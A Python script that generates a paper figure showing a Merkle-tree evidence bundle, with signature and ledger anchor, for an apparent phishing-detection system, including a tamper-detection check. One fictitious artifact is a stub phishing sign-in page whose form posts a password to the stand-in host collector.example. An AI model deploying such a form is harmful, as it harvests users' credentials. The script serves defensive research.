"""D4: one evidence bundle, its Merkle tree, signature and ledger anchor, built by the shipped code (replaces Fig. 4)."""
from __future__ import annotations

import hashlib
import tempfile

import matplotlib.pyplot as plt

from paper import style
from paper.figs._draw import arrow, blank, box, edge

ID, SLUG = "D4", "merkle_bundle"
SECTION = "IV-D Evidence and ledger"
REPLACES = "Fig. 4 (evidence chain)"
DUPLICATES_TABLE = ""
CAPTION = ("An evidence bundle built by packages/evidence from a fictitious artifact set for the drill brand "
           "(QCert Bank, .example domains). Leaves are SHA-256(0x00 ‖ name ‖ 0x00 ‖ SHA-256(content)), sorted by "
           "name; inner nodes SHA-256(0x01 ‖ left ‖ right); an odd node is promoted. Hashes are the real values, "
           "truncated to 8 hex digits. The root is signed with Ed25519 and only the root is anchored on the ledger. "
           "Flipping one byte of {tampered} changes its leaf and the root, and verification names that file.")
EXPLAIN = """
## What you are looking at

How we make evidence tamper-proof. When a domain is confirmed, everything we captured (the page, its certificate,
headers, registration data, a screenshot) is stored as files. This figure shows one real bundle built by our code from
a made-up drill example ("QCert Bank", with reserved .example domains).

## How to read it

- Bottom row: the five captured files, each with the start of its fingerprint (a SHA-256 hash, cut to 8 characters).
- Each level up combines two fingerprints into one, until a single fingerprint remains at the top: the root.
- The root is signed with our Ed25519 key, so anyone can check who produced it.
- Only the root (a short fingerprint) is written to the ledger. No page content and no personal data go on-chain.

## What it shows

- Change one byte in any file and its fingerprint changes, which changes every fingerprint above it and the root. We
  checked this when building the figure: flipping one byte of {tampered} made verification fail and name that file.
- The same check on the stored bundles of the seeded campaign caught a one-byte change in
  {tamper_measured} cases and verified {reverified} untouched bundles.

## Numbers to quote

- Root {root_short}…, 5 artifacts, Ed25519 signature verified: {verified}.
- Tamper test on stored bundles: {tamper_measured} detected (reports/metrics.json, evidence_ledger).

## Honest limits

- The artifacts in this figure are fictitious and labelled so; the hashes and the signature are computed by the
  real code from those bytes.
"""

BUNDLE_ID = "d4-figure-bundle"
KEY_HEX = hashlib.sha256(b"QCertChain paper figure D4 - fictitious demo signing key, not a secret").hexdigest()
ARTIFACTS = {
    "certificate.pem": b"-----BEGIN CERTIFICATE-----\n(fictitious drill certificate for login.qcertbank.example)\n"
                       b"-----END CERTIFICATE-----\n",
    "dom.html": b"<html><head><title>QCert Bank - Sign in (fictitious drill page)</title></head><body>"
                b"<form method='post' action='https://collector.example/c'><input type='password' name='p'></form>"
                b"</body></html>",
    "headers.json": b'{"server": "nginx", "content-type": "text/html; charset=utf-8"}',
    "screenshot.png": b"(placeholder bytes for a screenshot of the fictitious drill page)",
    "whois.json": b'{"domain": "login.qcertbank.example", "registrar": "Example Registrar", "created": "2026-12-01"}',
}
TAMPER = "dom.html"


def build(rerun: bool = False) -> dict:
    from evidence.bundle import build_bundle, verify_contents
    from evidence.merkle import leaf_hash, merkle_levels

    from paper import data
    with tempfile.TemporaryDirectory() as tmp:
        b = build_bundle(tmp, BUNDLE_ID, ARTIFACTS, KEY_HEX)
    expected = {a.name: a.sha256 for a in b.artifacts}
    ok = verify_contents(ARTIFACTS, b.root, b.signature, b.collector_pk, expected)
    bad = dict(ARTIFACTS)
    bad[TAMPER] = bytes([bad[TAMPER][0] ^ 1]) + bad[TAMPER][1:]
    tampered = verify_contents(bad, b.root, b.signature, b.collector_pk, expected)
    names = sorted(ARTIFACTS)
    leaves = [leaf_hash(n, bytes.fromhex(expected[n])) for n in names]
    levels = merkle_levels(leaves)
    if levels[-1][0].hex() != b.root:
        raise ValueError("merkle_levels disagrees with build_bundle's root")

    fig, ax = plt.subplots(figsize=(style.COL_W, 3.5))
    blank(ax, (0, 10), (0, 10.6))
    w, h = 1.8, 0.8
    xs = [1.0 + i * 2.0 for i in range(len(names))]
    files = [box(ax, x, 0.65, w, 1.0, n, expected[n][:8], kind="store", title_size=4.9) for x, n in zip(xs, names)]
    pos = [xs]
    ys = [2.2, 3.7, 5.2, 6.7]
    prev = [box(ax, x, ys[0], w, h, "leaf", leaves[i].hex()[:8], kind="plain", title_size=5.4)
            for i, x in enumerate(xs)]
    for f, l in zip(files, prev):
        arrow(ax, edge(f, "t"), edge(l, "b"))
    for li, level in enumerate(levels[1:], start=1):
        px = pos[-1]
        nxt_x = [(px[i] + px[i + 1]) / 2 for i in range(0, len(px) - 1, 2)] + ([px[-1]] if len(px) % 2 else [])
        is_root = li == len(levels) - 1
        cur = [box(ax, x, ys[li], w + (0.6 if is_root else 0), h, "root" if is_root else "node", hsh.hex()[:8],
                   kind="out" if is_root else "plain", title_size=5.6) for x, hsh in zip(nxt_x, level)]
        for i, c in enumerate(cur):
            kids = prev[2 * i: 2 * i + 2] if 2 * i + 1 < len(prev) else [prev[2 * i]]
            for k in kids:
                arrow(ax, edge(k, "t"), edge(c, "b"), dashed=len(kids) == 1)
        pos.append(nxt_x)
        prev = cur
    root = prev[0]
    sig = box(ax, 2.6, 8.6, 4.6, 1.05, "Ed25519 signature", b.signature[:16] + "…", kind="stage", title_size=5.8)
    anc = box(ax, 7.6, 8.6, 4.2, 1.05, "Ledger anchor", "EvidenceAnchor.anchor(id, root)", kind="stage",
              title_size=5.8)
    arrow(ax, edge(root, "t"), edge(sig, "b"))
    arrow(ax, edge(root, "t"), edge(anc, "b"))
    ax.text(5, 10.15, "fictitious drill artifacts · real hashes (8 hex shown) · only the root goes on-chain",
            ha="center", va="center", fontsize=5.2, color=style.TEXT2, style="italic")
    ax.text(5, 9.72, "dashed arrow: an odd node is promoted unchanged", ha="center", va="center", fontsize=5.0,
            color=style.TEXT2)
    style.save(fig, ID, SLUG)

    ev = data.metrics()["evidence_ledger"]
    return {"root": b.root, "root_short": b.root[:8], "signature": b.signature, "collector_pk": b.collector_pk,
            "artifacts": expected, "levels": [[x.hex() for x in lv] for lv in levels], "verified": bool(ok.valid),
            "tampered": TAMPER, "tamper_detected": not tampered.valid,
            "tamper_named": [f.artifact for f in tampered.failures],
            "tamper_measured": ev["one_byte_tamper_detected_and_file_named"],
            "reverified": ev["bundles_reverified_valid"],
            "n": {"artifacts": len(ARTIFACTS), "levels": len(levels)},
            "sources": ["packages/evidence build_bundle, verify_contents, merkle_levels (computed at build time)",
                        "reports/metrics.json: evidence_ledger (stored-bundle tamper test)"],
            "measured_at": ev["measured_at"]}
